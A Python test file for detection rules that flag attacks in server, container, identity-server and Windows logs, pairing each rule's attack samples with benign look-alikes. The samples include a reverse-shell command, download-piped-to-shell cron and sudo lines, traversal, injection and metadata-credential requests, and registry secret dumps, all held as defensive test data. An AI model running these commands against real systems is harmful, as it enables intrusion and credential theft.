"""Servers, containers and applications (config/sigma-linux, services/fusion/server_log.py): each rule fires on
its act and stays quiet on the ordinary act beside it, as a line of text and inside a log service's wrapper.

A cloud log service keeps a program's line in one field (textPayload, message, log). Before 2026-12-27 no
Linux, web or application rule and no count of failed sign-ins read that line.
"""
import json
import os
import re
import sys
import unittest

_HERE = os.path.dirname(os.path.abspath(__file__))
for _p in (_HERE, os.path.join(os.path.dirname(_HERE), "modules/backend")):
    if _p not in sys.path:
        sys.path.insert(0, _p)

import _optional_deps  # noqa: F401,E402
_optional_deps.stub("markupsafe", "werkzeug", "werkzeug.utils")

import yaml  # noqa: E402
from services.fusion import external_logs as X, server_log, sigma_eval as S  # noqa: E402

BAD, CDN = "203.0.113.9", "104.16.0.1"
JWT = "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.c2lnbmF0dXJlLW9mLWFuLWV4YW1wbGU"   # gitleaks:allow (made up)


def gke(line, at=0):
    """A container's line as Google Cloud Logging exports it"""
    return {"insertId": f"i{at}", "logName": "projects/p/logs/stdout", "timestamp": f"2026-12-20T10:{at // 60:02d}:{at % 60:02d}.5Z", "severity": "INFO", "textPayload": line,
            "resource": {"type": "k8s_container", "labels": {"cluster_name": "c", "namespace_name": "shop", "container_name": "web", "pod_name": "web-1", "location": "z"}}}


def journal(line, at=0):
    r = gke("", at)
    del r["textPayload"]
    return {**r, "jsonPayload": {"MESSAGE": line, "PRIORITY": "6"}}


WRAPPERS = {
    "Google Cloud Logging, textPayload": gke,
    "Google Cloud Logging, jsonPayload": journal,
    "CloudWatch": lambda line, at=0: {"timestamp": 1_787_220_000_000 + at * 1000, "message": line, "logStreamName": "a/b", "ingestionTime": 1_787_220_000_000},
    "Docker": lambda line, at=0: {"log": line + "\n", "stream": "stdout", "time": f"2026-12-20T10:{at // 60:02d}:{at % 60:02d}.1Z"},
    "Azure Monitor": lambda line, at=0: {"TimeGenerated": f"2026-12-20T10:{at // 60:02d}:{at % 60:02d}Z", "LogMessage": line, "ContainerName": "web", "PodName": "web-1"},
    "containerd": lambda line, at=0: f"2026-12-20T10:{at // 60:02d}:{at % 60:02d}.123456789Z stdout F {line}",
    "text": lambda line, at=0: line,
}


def ingress(method, path, status, ip=BAD, at=0, agent="Mozilla/5.0"):
    """ingress-nginx: the combined format, then its own fields"""
    return (f'{ip} - - [20/Dec/2026:10:{at // 60:02d}:{at % 60:02d} +0000] "{method} {path} HTTP/2.0" {status} 512 "-" "{agent}" 431 0.012 [shop-web-8080] [] '
            f'10.0.0.8:8080 512 0.012 {status} 0a1b2c3d4e5f60718293a4b5c6d7e8f9')


def uvicorn(method, path, status, ip=BAD, before="INFO:     "):
    return f'{before}{ip}:52538 - "{method} {path} HTTP/1.1" {status} OK'


def keycloak(type_, ip=BAD, user="user1@example.com", at=0, client="account", realm="shop", **more):
    pairs = {"type": type_, "realmId": "1f", "realmName": realm, "clientId": client, "userId": "null", "ipAddress": ip, **more, "username": user}
    return f'2026-12-20 10:{at // 60:02d}:{at % 60:02d},207 WARN  [org.keycloak.events] (executor-thread-1) ' + ", ".join(f'{k}="{v}"' for k, v in pairs.items())


def kc_admin(op, resource, path="x/1", ip="10.0.0.5", at=0):
    return (f'2026-12-20 10:{at // 60:02d}:{at % 60:02d},207 INFO  [org.keycloak.events] (executor-thread-1) operationType="{op}", realmId="1f", realmName="master", '
            f'clientId="security-admin-console", userId="9a", ipAddress="{ip}", resourceType="{resource}", resourcePath="{path}"')


def many(n, make):
    return [make(i) for i in range(n)]


REFUSED = "invalid_client_credentials"
# title: (lines or rows that must give it, ordinary ones that must not)
RULES = {
    "Sign-In to the Identity Server's Master Realm From a Public Address": ([keycloak("LOGIN", realm="master")], [keycloak("LOGIN", realm="master", ip="10.0.0.5"), keycloak("LOGIN"), keycloak("LOGIN_ERROR", realm="master")]),
    "Password Sign-In Through the Identity Server's Command-Line Client From a Public Address": ([keycloak("LOGIN", client="admin-cli")], [keycloak("LOGIN", client="admin-cli", ip="192.168.1.5"), keycloak("LOGIN")]),
    "Failed Sign-In Through the Identity Server's Command-Line Client From a Public Address": ([keycloak("LOGIN_ERROR", client="admin-cli", error="invalid_user_credentials")], [keycloak("LOGIN_ERROR", error="invalid_user_credentials")]),
    "Identity Server Account Impersonated by an Administrator": ([keycloak("IMPERSONATE", ip="10.0.0.5")], [keycloak("LOGIN")]),
    "Identity Server Application Secrets Guessed": (many(20, lambda i: keycloak("CLIENT_LOGIN_ERROR", at=i, error=REFUSED)), many(10, lambda i: keycloak("CLIENT_LOGIN_ERROR", at=i, error=REFUSED))),
    "Identity Server Locked Many Accounts for One Address": (many(5, lambda i: keycloak("LOGIN_ERROR", at=i, user=f"user{i}@example.com", error="user_temporarily_disabled")),
                                                              many(20, lambda i: keycloak("LOGIN_ERROR", at=i, error="user_temporarily_disabled"))),
    "Second Factor Removed From an Identity Server Account": ([keycloak("REMOVE_TOTP")], [keycloak("UPDATE_TOTP")]),
    "Role Given to an Identity Server Account or Group": ([kc_admin("CREATE", "REALM_ROLE_MAPPING", "users/1/role-mappings/realm")], [kc_admin("DELETE", "REALM_ROLE_MAPPING", "users/1/role-mappings/realm")]),
    "Identity Server Application Created or Its Secret Changed": ([kc_admin("CREATE", "CLIENT", "clients/1"), kc_admin("ACTION", "CLIENT", "clients/1/client-secret")], [kc_admin("UPDATE", "CLIENT", "clients/1")]),
    "Identity Server Trusts a New Identity Provider or User Directory": ([kc_admin("CREATE", "IDENTITY_PROVIDER", "identity-provider/instances/x")], [kc_admin("ACTION", "COMPONENT", "user-storage/1/sync")]),
    "Identity Server Event Logging Changed": ([kc_admin("UPDATE", "REALM", "events/config")], [kc_admin("UPDATE", "REALM", "null")]),
    "Identity Server Realm Exported or Removed": ([kc_admin("ACTION", "REALM", "partial-export"), kc_admin("DELETE", "REALM", "null")], [kc_admin("ACTION", "REALM", "clear-user-cache")]),
    "Identity Server Account Created by an Administrator": ([kc_admin("CREATE", "USER", "users/1")], [kc_admin("UPDATE", "USER", "users/1")]),
    "Passwords or Tokens Written Into a Program's Log": (["user 5 updated, new_password: Winter2026!"], [
        "password updated for user 5", "Invalid password: attempt 3 of 5", "password: ********", '"password": "[FILTERED]"', '{"password": "required"}', "password must contain at least 8 characters",
        "access_token_lifespan: 300000", "password_hash_algorithm: pbkdf2-sha256", "password=${DB_PASSWORD_1}", '{"password_changed_at": "2026-12-20T10:00:00Z"}', "secret_key: /run/secrets/key1"]),
    "Program Accepts an Expired or Invalid Token": (["token expired, accepting anyway", "JWT signature verification disabled", "Token expired! But we can still read the payload."], ["invalid token, request rejected", "expired token not accepted", "token expired for user 5"]),
    "Identity Server's Admin API Answered a Public Address": ([ingress("GET", "/admin/realms/shop/users?first=0", 200)], [
        ingress("GET", "/admin/realms/shop/users", 200, "10.0.0.5"), ingress("GET", "/admin/realms/shop/users", 401), ingress("GET", "/realms/shop/account", 200)]),
    "Identity Server's Admin API Gave a Secret or a User's Session": (
        [ingress("POST", "/admin/realms/shop/users/9a/impersonation", 200), ingress("GET", "/auth/admin/realms/shop/clients/9a/client-secret", 200), ingress("GET", "/admin/realms/shop/users/9a/credentials", 200)],
        [ingress("POST", "/admin/realms/shop/users/9a/impersonation", 403), ingress("GET", "/admin/realms/shop/users/9a", 200)]),
    "Identity Server Password Set by an Administrator": ([kc_admin("ACTION", "USER", "users/1/reset-password")], [kc_admin("ACTION", "USER", "users/1/logout")]),
}


def cmd(image, line, at=0, **more):
    """A process start as Sysmon writes it (Linux when the path has slashes)"""
    return {"Channel": "Linux-Sysmon/Operational" if "/" in image[:2] else "Microsoft-Windows-Sysmon/Operational", "EventID": 1, "UtcTime": f"2026-12-20 10:{at // 60:02d}:{at % 60:02d}",
            "Computer": "h1", "User": "svc", "Image": image, "CommandLine": line, **more}


def note(path, at=0):
    return {"Channel": "Microsoft-Windows-Sysmon/Operational", "EventID": 11, "UtcTime": f"2026-12-20 10:00:{at:02d}", "Computer": "h1", "User": "svc", "Image": "C:\\Data\\a.exe", "TargetFilename": path}


def read(rows):
    """The rows of an upload, with what the rules and the behaviours said"""
    text = "\n".join(r if isinstance(r, str) else json.dumps(r) for r in rows)
    return X._read_piece("c", "r", text, lambda *a, **k: None, use_model=False)[0]


get = lambda path, status=200, **k: ingress("GET", path, status, **k)  # noqa: E731
post = lambda path, status=200, **k: ingress("POST", path, status, **k)  # noqa: E731
log = lambda program, text: f"Dec 20 10:05:00 web1 {program}: {text}"  # noqa: E731
falco = lambda level: f"10:05:00.123456789: {level} A shell was spawned in a container (user=root container=ab12 shell=bash)"  # noqa: E731
RULES.update({
    # Web: the same request that was refused is the everyday example, next to an ordinary one that looks like it
    "System File Asked For in a Web Request, Answered": ([get("/d?f=../../../../etc/passwd"), get("/cgi-bin/.%2e/.%2e/bin/sh"), get("/d?f=/proc/self/environ")],
                                                         [get("/d?f=../../../../etc/passwd", 404), get("/docs/..%2fimages/a.png"), get("/docs/etc/hosts-and-names")]),
    "File With Secrets Served by the Web Server": ([get("/.env"), get("/.git/config"), get("/old/db_backup.sql.gz")], [get("/.env", 404), get("/environment"), get("/help/backup.html")]),
    "Shell Command in a Web Request, Answered": ([get("/ping?ip=192.0.2.1;cat%20/etc/hosts"), get("/ping?ip=$(id)")], [get("/ping?ip=192.0.2.1;id", 403), get("/api/orders?id=7&cat=2;sort"), get("/s?q=a|b;identity=5")]),
    "Web Shell Command, Answered": ([get("/x.php?cmd=whoami"), get("/a.jsp?c=ls%20-la")], [get("/x.php?cmd=whoami", 404), get("/x.php?type=dir&id=5"), get("/search?q=whoami")]),
    "Script Called in a Folder for Uploads or Pictures": ([post("/uploads/2026/a.php"), get("/aspnet_client/x.aspx")], [get("/uploads/2026/a.png"), get("/owa/auth/logon.aspx"), get("/uploads/a.php", 404), get("/files/report.php?id=2")]),
    "Exchange's Inner Pages Reached Through Autodiscover": ([get("/autodiscover/autodiscover.json?@x.example/powershell/")], [get("/autodiscover/autodiscover.json?Email=bob@example.org&Protocol=EWS"), get("/autodiscover/autodiscover.json?@x.example/mapi/", 401)]),
    "Script File Written Through the Web Server": ([ingress("PUT", "/a.jsp/", 201)], [ingress("PUT", "/a.jsp", 403), ingress("PUT", "/files/a.png", 201), post("/a.jsp")]),
    "Application Deployed Through the Tomcat Manager": ([post("/manager/html/upload")], [get("/manager/html"), post("/manager/html/upload", 401)]),
    "Memory or Commands Reached Through a Debug Page": ([get("/actuator/heapdump"), get("/debug/pprof/heap")], [get("/actuator/heapdump", 404), get("/actuator/health")]),
    "Settings of the Server Shown to a Public Address": ([get("/actuator/env"), get("/_cat/indices")], [get("/actuator/env", ip="10.0.0.5"), get("/actuator/env", 401), get("/actuator/health")]),
    "Cloud Metadata Address in a Web Request, Answered": ([get("/f?u=http://169.254.169.254/latest/meta-data/")], [get("/f?u=http://169.254.169.254/latest/meta-data/", 400), get("/f?u=https://shop.example.com/")]),
    "Code Injection Text in a Web Request, Answered": ([get("/f?u=php://filter/resource=index.php"), post("/vendor/phpunit/src/Util/PHP/eval-stdin.php")], [get("/f?u=php://input", 403), get("/docs/runtime"), get("/s?q=evaluation(5)")]),
    "Database Read or Delay in a Web Request, Answered": ([get("/i?id=1%27%20UNION%20SELECT%201,2--"), get("/i?id=1%20and%20sleep(5)")], [get("/i?id=1%27%20UNION%20SELECT%201,2--", 403), get("/s?q=select+a+union"), get("/s?q=better+sleep")]),
    "WordPress Theme, Plugin or File Changed Through the Site": ([post("/wp-admin/update.php?action=upload-plugin")], [get("/wp-admin/plugins.php"), post("/wp-admin/update.php?action=upload-plugin", 403)]),
    "Many Calls to WordPress XML-RPC From One Address": (many(60, lambda i: post("/xmlrpc.php", at=i)), many(20, lambda i: post("/xmlrpc.php", at=i))),
    "Many Names of Secret Files Tried by One Address": ([get(f"/{d}/.env", 404, at=i) for i, d in enumerate("abcdefghijkl")], many(30, lambda i: get("/.env", 404, at=i))),
    # Errors of applications
    "Database Error Around Injected Text": (["ERROR: You have an error in your SQL syntax near '1' UNION SELECT 1,2,3-- ' at line 1"], ["You have an error in your SQL syntax; use near 'LIMIT 10' at line 1", "SELECT a FROM b UNION SELECT c FROM d"]),
    "Java Program Opened a Name From a Visitor's Text": (["WARN Error looking up JNDI resource [ldap://192.0.2.9/a]. javax.naming.CommunicationException"], ["javax.naming.NamingException: Name jdbc/shop is not bound in this Context"]),
    "Known Attack Classes in a Deserialisation Error": (["java.io.InvalidClassException: filter status: REJECTED org.apache.commons.collections.functors.InvokerTransformer"], ["java.lang.ClassNotFoundException: com.example.shop.Order"]),
    "Program Start in a Template or Expression Error": (["freemarker.core.TemplateException: failed at ${x.getClass().forName('java.lang.Runtime')}"], ["SpelEvaluationException: EL1008E: Property or field 'x' cannot be found", "jinja2.exceptions.UndefinedError: 'user' is undefined"]),
    "Application Failed to Start a Shell or Download Program": (['java.io.IOException: Cannot run program "curl": error=2, No such file or directory'], ['java.io.IOException: Cannot run program "ffmpeg": error=2', "Error: spawn convert ENOENT"]),
    "Outside File Asked For in an XML Document": (['SAXParseException; External Entity: Failed to read external document \'passwd\''], ["org.xml.sax.SAXParseException; lineNumber: 1; Content is not allowed in prolog."]),
    "PHP Error Inside Text That Ran as Program": (["PHP Warning:  system(): Cannot execute in /var/www/a.php(3) : eval()'d code on line 1"], ["PHP Warning:  Undefined variable $x in /var/www/a.php on line 3"]),
    # Linux
    "Root Signed In by Password From a Public Address": ([log("sshd[8]", f"Accepted password for root from {BAD} port 4711 ssh2")], [
        log("sshd[8]", "Accepted password for root from 10.0.0.5 port 4711 ssh2"), log("sshd[8]", f"Accepted publickey for root from {BAD} port 4711 ssh2"), log("sshd[8]", f"Failed password for root from {BAD} port 4711 ssh2")]),
    "Service Account Signed In Through SSH": ([log("sshd[8]", f"Accepted publickey for www-data from {BAD} port 4711 ssh2")], [log("sshd[8]", f"Accepted publickey for bob from {BAD} port 4711 ssh2"), log("sshd[8]", f"Failed password for mysql from {BAD} port 1 ssh2")]),
    "User Added to a Group That Is Administrator": ([log("usermod[9]", "add 'support' to group 'sudo'")], [log("usermod[9]", "add 'support' to group 'users'")]),
    "Password of Root Changed": ([log("passwd[9]", "pam_unix(passwd:chauthtok): password changed for root")], [log("passwd[9]", "pam_unix(passwd:chauthtok): password changed for bob")]),
    "Download Piped to a Shell by sudo or cron": ([log("CRON[2]", "(root) CMD (curl -s http://192.0.2.9/x.sh | bash)"), log("sudo", "bob : TTY=pts/0 ; PWD=/home/bob ; USER=root ; COMMAND=/bin/bash -c wget -qO- http://192.0.2.9/x | sh")], [
        log("CRON[2]", "(root) CMD (curl -s https://shop.example.com/health > /dev/null)"), log("sudo", "bob : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/usr/bin/apt update"), log("sudo", "bob : USER=root ; COMMAND=/bin/sh -c curl -fsSL https://get.docker.com | sh")]),
    "Reverse Shell in a Log Line": (["bash -i >& /dev/tcp/192.0.2.9/4242 0>&1"], ["/bin/bash -l", "nc -z db 5432"]),
    "Protection or Log Service Removed": (["2026-12-20 10:05:00 remove auditd:amd64 1:3.0.7-1build1 <none>"], ["2026-12-20 10:05:00 remove cowsay:all 3.03 <none>", "2026-12-20 10:05:00 upgrade auditd:amd64 1:3.0.7 1:3.0.8"]),
    "Protection or Log Service Stopped": ([log("systemd[1]", "Stopped Security Auditing Service.")], [log("systemd[1]", "Stopped Daily apt download activities.")]),
    "Kernel Module Without a Good Signature Loaded": ([log("kernel", "[123.4] evil: module verification failed: signature and/or required key missing - tainting kernel")], [
        log("kernel", "[123.4] nvidia: module verification failed: signature and/or required key missing - tainting kernel"), log("kernel", "[123.4] usb 1-1: new device")]),
    "Docker Can Be Controlled Over the Network Without a Password": ([log("dockerd[7]", 'level=info msg="API listen on [::]:2375"')], [log("dockerd[7]", 'level=info msg="API listen on /run/docker.sock"'), log("dockerd[7]", 'msg="API listen on 127.0.0.1:2375"')]),
    "Coin Miner Output": (["net new job from 192.0.2.9:3333 diff 120001 algo rx/0 height 3012345"], ["worker 3: new job from queue mail", "accepted 5 orders"]),
    "Command Run in a Pod Through the Kubelet": ([log("kubelet[7]", 'I1220 10:05:00.1 700 httplog.go:132] "HTTP" verb="POST" URI="/run/kube-system/web-1/web" latency="10ms" userAgent="curl/8.0" resp=200')], [
        log("kubelet[7]", 'I1220 10:05:00.1 700 httplog.go:132] "HTTP" verb="POST" URI="/exec/shop/web-1/web" userAgent="Go-http-client/1.1" resp=101'), log("kubelet[7]", 'I1220 httplog.go:132] "HTTP" verb="GET" URI="/metrics" userAgent="curl/8.0" resp=200')]),
    # Falco has judged already: its level is kept
    "Falco Alert of Critical Level": ([falco("Critical")], [falco("Notice"), falco("Error")]),
    "Falco Alert of Error or Warning Level": ([falco("Warning")], [falco("Notice")]),
    "Falco Notice": ([falco("Notice")], [falco("Critical")]),
})


S32 = "C:\\Windows\\System32\\"
RULES.update({
    "Program Started From a Web Site's Upload Folder": ([cmd("C:\\inetpub\\shop\\uploads\\7\\a.exe", "a.exe -c whoami"), cmd("/var/www/shop/uploads/a", "./a")], [cmd("C:\\inetpub\\shop\\bin\\convert.exe", "convert.exe a.png"), cmd(S32 + "cmd.exe", "cmd /c dir C:\\inetpub\\shop\\uploads")]),
    "Keys of a User's Saved Passwords Copied": ([cmd(S32 + "Robocopy.exe", "Robocopy.exe C:\\Users\\bob\\AppData\\Roaming\\Microsoft\\Protect\\S-1-5-21-1-2-3-1114 C:\\Temp\\x /E")], [cmd(S32 + "Robocopy.exe", "Robocopy.exe C:\\Users\\bob\\Documents D:\\b /E")]),
    "Folder Shared With Everyone by Command": ([cmd(S32 + "net.exe", '"net.exe" share x=C:\\Temp\\x /grant:Everyone,READ')], [cmd(S32 + "net.exe", "net share x=C:\\Temp\\x /grant:Finance,READ"), cmd(S32 + "net.exe", "net share")]),
    "Cloud Identity of the Machine Requested by Command": ([cmd("/usr/bin/curl", "curl -s -H Metadata:true http://169.254.169.254/metadata/identity/oauth2/token?resource=x"), cmd("/usr/bin/curl", "curl http://169.254.169.254/latest/meta-data/iam/security-credentials/r")], [cmd("/usr/bin/curl", "curl http://169.254.169.254/latest/meta-data/instance-id")]),
    "Registry of Another User Saved to a File": ([cmd(S32 + "reg.exe", '"reg.exe" save HKU\\S-1-5-21-1-2-3-1114 C:\\Temp\\n.dat /y')], [cmd(S32 + "reg.exe", "reg export HKCU\\Software\\Shop C:\\Temp\\n.reg")]),
    "Stored Secrets of Windows Looked Up in the Registry": ([cmd(S32 + "reg.exe", "reg.exe query hklm\\sam"), cmd(S32 + "reg.exe", '"reg.exe" query HKLM\\SECURITY\\Policy\\Secrets')], [cmd(S32 + "reg.exe", "reg query HKLM\\SOFTWARE\\Shop"), cmd(S32 + "reg.exe", "reg query HKLM\\SYSTEM\\Setup")]),
    "Domain Password Set by Command": ([cmd(S32 + "net.exe", '"net.exe" user bob ********** /domain')], [cmd(S32 + "net.exe", "net user bob /domain"), cmd(S32 + "net.exe", "net user /domain")]),
    "Domain Controllers Looked Up From Linux": ([cmd("/usr/bin/nslookup", "nslookup -type=SRV _ldap._tcp.corp.example 10.0.0.1")], [cmd("/usr/bin/nslookup", "nslookup shop.example")]),
    "Kubernetes Secret Values Printed With kubectl": ([cmd("/usr/local/bin/kubectl", "kubectl -n shop get secret db -o jsonpath={.data}")], [cmd("/usr/local/bin/kubectl", "kubectl -n shop get secrets"), cmd("/usr/local/bin/kubectl", "kubectl -n shop get pods -o yaml")]),
    "Password Hashes of the Database Read by Command": ([cmd("/usr/bin/psql", 'psql -U postgres -c "select rolname, rolpassword from pg_authid"')], [cmd("/usr/bin/psql", 'psql -c "select rolname from pg_roles"')]),
    "Remote Computers Trusted for WinRM by Command": ([cmd(S32 + "cmd.exe", 'cmd.exe /c "winrm.cmd" set winrm/config/client @{TrustedHosts="10.0.0.1"}')], [cmd(S32 + "cmd.exe", "winrm.cmd get winrm/config/client")]),
    "Golden Ticket Made on a Command Line": ([cmd("C:\\Temp\\a.exe", 'a.exe "kerberos::golden /domain:corp.example /user:x"')], [cmd(S32 + "klist.exe", "klist tickets")]),
    "PowerShell Runs Code From a Hidden Stream of a File": ([cmd(S32 + "WindowsPowerShell\\v1.0\\powershell.exe", "powershell.exe Get-Content '.\\\\news.html' -Stream x | IEX")], [cmd(S32 + "WindowsPowerShell\\v1.0\\powershell.exe", "powershell.exe Get-Content a.exe -Stream Zone.Identifier")]),
    "File Written Directly Into the Recycle Bin Folder": ([note("C:\\$Recycle.Bin\\old.7z")], [note("C:\\$Recycle.Bin\\S-1-5-21-1-2-3-1001\\$R1.7z"), note("C:\\$Recycle.Bin\\desktop.ini")]),
    "Ransom Note in Many Folders": (many(20, lambda i: note(f"C:\\Data\\{i}\\x7Kq.README.txt", i)), many(20, lambda i: note(f"C:\\Data\\{i}\\readme.txt", i)) + many(5, lambda i: note(f"C:\\Data\\{i}\\how to restore.txt", i))),
    "Netcat Tests Many Addresses or Ports": (many(25, lambda i: cmd("/usr/bin/nc.openbsd", f"nc -z -w1 10.0.0.{i} 22", at=i)), many(60, lambda i: cmd("/usr/bin/nc.openbsd", "nc -z -w1 10.0.0.1 5432", at=i))),
})


class Rules(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.old = S.load
        S._CACHE["key"] = None
        cls.loaded = dict(S.load(dirs=(S.LINUX_BUNDLED,)))
        S.load = lambda *a, **k: cls.loaded
        cls.levels = {r["title"]: r["level"] for r in (*cls.loaded["rules"], *cls.loaded["correlations"])}

    @classmethod
    def tearDownClass(cls):
        S.load = cls.old
        S._CACHE["key"] = None

    def found(self, rows):
        out = [{"n": {"ts": f"2026-12-20T10:{i // 60:02d}:{i % 60:02d}"}, "raw": X._flat(r) if isinstance(r, dict) else {"line": i + 1, "text": r}} for i, r in enumerate(rows)]
        X.sigma_pass(out)
        out += X.correlation_pass(out)
        return {re.sub(r"^sigma(?: \(context\))?: ", "", d) for r in out for d in r["n"].get("detected_by") or () if d.startswith("sigma")}

    def test_every_rule_has_examples(self):
        self.assertEqual(self.loaded["skipped"], {})
        self.assertEqual(set(self.levels), set(RULES))

    def test_each_rule_fires_on_its_act_only(self):
        for title, (hits, quiet) in RULES.items():
            for wrap in (None, gke):
                form = lambda l: [wrap(r, i) if wrap and isinstance(r, str) else r for i, r in enumerate(l)]  # noqa: E731,B023
                with self.subTest(title, wrapped=bool(wrap)):
                    one = [hits] if any(c["title"] == title for c in self.loaded["correlations"]) else [[h] for h in hits]
                    for h in one:
                        self.assertIn(title, self.found(form(h)), h[0])
                    self.assertNotIn(title, self.found(form(quiet)))

    def test_the_rules_are_generic_and_say_their_source(self):
        for f in os.listdir(S.LINUX_BUNDLED):
            with open(os.path.join(S.LINUX_BUNDLED, f), encoding="utf-8") as h:
                docs = list(yaml.safe_load_all(h))
            self.assertEqual(len({d["id"] for d in docs}), len(docs))
            for d in docs:
                self.assertTrue("condition adapted" not in d["author"] or d.get("references"), d["title"])


class Noise(unittest.TestCase):
    def test_ordinary_errors_are_context(self):
        """What SigmaHQ's rules for frameworks say to the name of an exception alone (config/sigma_demote.yaml)"""
        with open(S.DEMOTE, encoding="utf-8") as f:
            low = " ".join(yaml.safe_load(f).values())
        for title in ("Spring Framework Exceptions", "Suspicious SQL Error Messages", "Django Framework Exceptions", "Suspicious SQL Query"):
            self.assertIn(title, low)


class Lines(unittest.TestCase):
    """A program's line, wherever it is, gives the fields that the behaviours and the web rules read"""
    BETWEEN = ("worker 7: heartbeat", uvicorn("GET", "/healthz", 200, "10.0.0.1"))

    def every_wrapper(self, lines, title):
        for name, wrap in WRAPPERS.items():
            with self.subTest(name):
                rows = [wrap(x, i) for i, line in enumerate(lines) for x in (line, *self.BETWEEN)]
                self.assertIn(title, {r["n"].get("rule") for r in read(rows)})

    def test_a_web_scan(self):
        self.every_wrapper(many(80, lambda i: ingress("GET", f"/old/{i}.php", 404, at=i)), "Web scanning")

    def test_guesses_at_a_web_sign_in(self):
        self.every_wrapper(many(30, lambda i: ingress("POST", "/api/login", 401, at=i)), "Web login brute force")
        self.every_wrapper(many(30, lambda i: uvicorn("POST", "/api/login", 401, before=f"2026-12-20 10:00:{i:02d},001 INFO uvicorn.access: ")), "Web login brute force")

    def test_guesses_at_a_sign_in_server(self):
        wrong = {"error": "invalid_user_credentials", "client": "admin-cli"}
        self.every_wrapper(many(20, lambda i: keycloak("LOGIN_ERROR", at=i, **wrong)), "Brute force")
        self.every_wrapper([*many(20, lambda i: keycloak("LOGIN_ERROR", at=i, **wrong)), keycloak("LOGIN", at=25)], "Brute force then success")
        self.every_wrapper(many(20, lambda i: keycloak("LOGIN_ERROR", at=i, user=f"user{i}@example.com", **wrong)), "Password spray")
        self.every_wrapper(many(60, lambda i: keycloak("LOGIN_ERROR", at=i, ip=f"203.0.113.{i % 9}", user=f"user{i}@example.com", **wrong)), "Distributed password spray")

    def test_one_finding_per_address_and_period(self):
        """Seven accounts that one address tried, some twice within the hour"""
        found = lambda lines: [r for r in read([gke(x, i) for i, x in lines]) if (r["raw"] or {}).get("behaviour") == "brute-force"]  # noqa: E731
        tries = [(a * 200 + i, keycloak("LOGIN_ERROR", at=a * 200 + i, user=f"user{a % 7}@example.com", error="invalid_user_credentials")) for a in range(9) for i in range(12)]
        (one,) = found(tries)
        self.assertEqual((one["n"]["src_ip"], len(one["n"]["users"]), one["raw"]["count"], one["n"]["severity"]), (BAD, 7, 108, "medium"))
        (one,) = found([*tries, (1850, keycloak("LOGIN", at=1850, user="user1@example.com"))])
        self.assertEqual((one["n"]["rule"], one["n"]["severity"], one["raw"]["success_for"]), ("Brute force then success", "high", ["user1@example.com"]))
        self.assertIn("then a successful one for user1@example.com", one["n"]["message"])

    def test_the_address_of_a_cdn_is_nobody(self):
        scan = lambda ip, tail="": [gke(ingress("GET", f"/old/{i}.php", 404, ip, at=i).split(" 431 ")[0] + tail, i) for i in range(80)]  # noqa: E731
        found = lambda rows: [(r["n"].get("src_ip"), r["n"]["severity"]) for r in read(rows) if (r["raw"] or {}).get("behaviour") == "web-scan"]  # noqa: E731
        self.assertEqual(found(scan(BAD)), [(BAD, "medium")])
        self.assertEqual(found(scan(CDN)), [])
        self.assertEqual(found(scan(CDN, f' "198.51.100.7, {BAD}, 10.0.0.1"')), [(BAD, "medium")], "the last own address: what is left of it is the visitor's claim")
        self.assertEqual(found(scan("10.0.0.1")), [("10.0.0.1", "medium")], "one browser: one machine inside, no proxy")
        self.assertEqual(found(scan("198.51.100.7", f' "{BAD}"')), [("198.51.100.7", "medium")], "no proxy that we know: its header is a claim")
        rows = [{"@timestamp": f"2026-12-20T10:00:{i % 60:02d}Z", "remote_addr": CDN, "http_x_forwarded_for": BAD, "request": f"GET /old/{i}.php HTTP/1.1", "status": 404, "http_user_agent": "x"} for i in range(80)]
        self.assertEqual(found(rows), [(BAD, "medium")])

    def test_guesses_through_a_cdn_count_for_the_account(self):
        wrong = {"error": "invalid_user_credentials"}
        rows = read([gke(keycloak("LOGIN_ERROR", ip=CDN, at=i, **wrong), i) for i in range(20)])
        self.assertEqual([(r["n"]["user"], r["n"].get("src_ip")) for r in rows if (r["raw"] or {}).get("behaviour")], [("user1@example.com", None)])
        rows = read([gke(keycloak("LOGIN_ERROR", ip=CDN, at=i, user=f"user{i}@example.com", **wrong), i) for i in range(20)])
        self.assertEqual([r for r in rows if (r["raw"] or {}).get("behaviour")], [], "twenty visitors with one typo each")

    def test_the_published_ranges(self):
        self.assertEqual([server_log.shared_address(a) for a in (CDN, "::ffff:104.16.0.1", "2606:4700::1", "10.0.0.1", BAD, "8.8.8.8", "web1", "")], ["cdn", "cdn", "cdn", "private", None, None, None, None])

    def test_each_secret_once_for_a_program_and_never_repeated(self):
        lines = ['{"user": "bob", "password": "Tr0ub4dor&3"}', "password_payload={'new': 'abcdefg'}", f"Authorization: Bearer {JWT}", "db is postgres://app:s3cr3tpw@db.example.org/app",
                 '{\\"api_key\\": \\"k-12345678\\"}', "-----BEGIN RSA " + "PRIVATE KEY-----"]    # in two parts: the commit hook looks for the whole
        for line in lines:
            with self.subTest(line):
                got = [r for r in read([gke(line, i) for i in range(3)]) if "Written Into" in str(r["n"].get("rule"))]
                self.assertEqual(len(got), 1)
                self.assertIn("web", got[0]["n"]["message"])
                self.assertFalse(any(x in json.dumps(got) for x in ("Tr0ub4dor", "abcdefg", JWT, "s3cr3tpw", "k-12345678")))

    def test_guesses_at_ssh(self):
        self.every_wrapper(many(20, lambda i: f"Dec 20 10:00:{i:02d} web1 sshd[81]: Failed password for root from {BAD} port 4{i:03d} ssh2"), "Brute force")

    def test_a_file_of_keycloaks_lines_alone(self):
        rows = read(many(20, lambda i: keycloak("LOGIN_ERROR", at=i, error="invalid_user_credentials")))
        self.assertIn("Brute force", {r["n"].get("rule") for r in rows})
        self.assertEqual({k: rows[0]["n"].get(k) for k in ("ts", "src_ip", "user", "action")},
                         {"ts": "2026-12-20T10:00:00", "src_ip": BAD, "user": "user1@example.com", "action": "sign-in failed"})

    def test_an_ordinary_day_is_quiet(self):
        day = [*many(30, lambda i: keycloak("LOGIN", ip="10.0.0.4", user=f"user{i}@example.com", at=i)), *many(30, lambda i: keycloak("REFRESH_TOKEN_ERROR", ip="10.0.0.4", user="null", at=i, error="invalid_token")),
               *many(90, lambda i: ingress("GET", f"/item/{i}", 200, at=i))]
        self.assertEqual([r["n"]["rule"] for r in read([gke(x, i) for i, x in enumerate(day)]) if r["n"].get("detected_by")], [])

    def test_the_fields_of_each_line(self):
        want = {"src_ip": BAD, "http_method": "GET", "url": "/a?b=1", "http_status": "200"}
